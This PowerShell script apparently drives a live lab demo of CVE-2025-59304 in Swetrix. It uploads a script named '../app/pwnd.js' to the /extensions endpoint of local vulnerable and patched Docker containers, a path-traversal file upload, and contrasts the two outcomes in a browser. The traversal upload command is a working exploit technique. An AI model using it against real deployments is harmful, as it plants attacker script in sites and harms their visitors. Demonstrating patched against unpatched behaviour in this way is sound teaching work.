# EP2 — CVE-2025-59304 live demo
# Authors: Rafael Lombardi, Bianca Galvao, Felipe Cordeiro
# Based on DepthFirst Security public analysis

$ts = Get-Date -Format "HHmmss"

$payloadPath = Join-Path $PSScriptRoot 'pwnd.js'
# ════════════════════════════════════════════════════════════════
# PHASE 1 — VULNERABLE :8080
# ════════════════════════════════════════════════════════════════
Write-Host "`n=== [1] VULNERABLE :8080 ===" -ForegroundColor Yellow
Invoke-RestMethod -Method Post "http://127.0.0.1:8080/lab/cdn-fail?enabled=1" | Out-Null
curl.exe -sS -X POST "http://127.0.0.1:8080/extensions" `
  -F "file=@$payloadPath;filename=../app/pwnd.js"
Write-Host ""
docker exec swetrix-vulnerable-50b23bbdf sh -c "ls -la /app/pwnd.js"
# countdown → auto-open in browser
Write-Host ""
5..1 | ForEach-Object {
  Write-Host "`r--- Browser opening in $_... " -ForegroundColor Cyan -NoNewline
  Start-Sleep -Seconds 1
}
Write-Host "`r--- Browser opening NOW          " -ForegroundColor Green
Start-Sleep -Milliseconds 300
Start-Process "http://127.0.0.1:8080/?demo=$ts"
# ⏸ ── PAUSE: explain the visible page modification ────────────
Write-Host ""
Write-Host "================================================================" -ForegroundColor Magenta
Write-Host "  VULNERABLE SITE NOW LOADS THE UPLOADED DEMO SCRIPT" -ForegroundColor Magenta
Write-Host "  Point at the browser. Explain the impact. Then press Enter" -ForegroundColor Magenta
Write-Host "  to run the SAME attack against the PATCHED container." -ForegroundColor Magenta
Write-Host "================================================================" -ForegroundColor Magenta
Read-Host "`nPress ENTER to continue to the patched version"
# ════════════════════════════════════════════════════════════════
# PHASE 2 — PATCHED :8081
# ════════════════════════════════════════════════════════════════
Write-Host "`n=== [2] PATCHED :8081 (same payload) ===" -ForegroundColor Green
Invoke-RestMethod -Method Post "http://127.0.0.1:8081/lab/cdn-fail?enabled=1" | Out-Null
curl.exe -sS -X POST "http://127.0.0.1:8081/extensions" `
  -F "file=@$payloadPath;filename=../app/pwnd.js"
Write-Host ""
docker exec swetrix-patched-7d8b972 sh -c "test -f /app/pwnd.js && echo LEAKED || echo 'NOT FOUND -> patch worked'"
Write-Host ""
docker exec swetrix-patched-7d8b972 sh -c "ls -lt /tmp/*.js 2>/dev/null | head -3"
# countdown → auto-open in browser (page should stay unchanged)
Write-Host ""
5..1 | ForEach-Object {
  Write-Host "`r--- Browser opening in $_... " -ForegroundColor Cyan -NoNewline
  Start-Sleep -Seconds 1
}
Write-Host "`r--- Browser opening NOW          " -ForegroundColor Green
Start-Sleep -Milliseconds 300
Start-Process "http://127.0.0.1:8081/?demo=$ts"
Write-Host ""
Write-Host "================================================================" -ForegroundColor Green
Write-Host "  SAME UPLOAD, PATCHED CONTAINER: PAGE REMAINS UNMODIFIED" -ForegroundColor Green
Write-Host "================================================================" -ForegroundColor Green

# ════════════════════════════════════════════════════════════════
# reset lab toggle for repeated runs
# ════════════════════════════════════════════════════════════════
Invoke-RestMethod -Method Post "http://127.0.0.1:8080/lab/cdn-fail?enabled=0" | Out-Null
Invoke-RestMethod -Method Post "http://127.0.0.1:8081/lab/cdn-fail?enabled=0" | Out-Null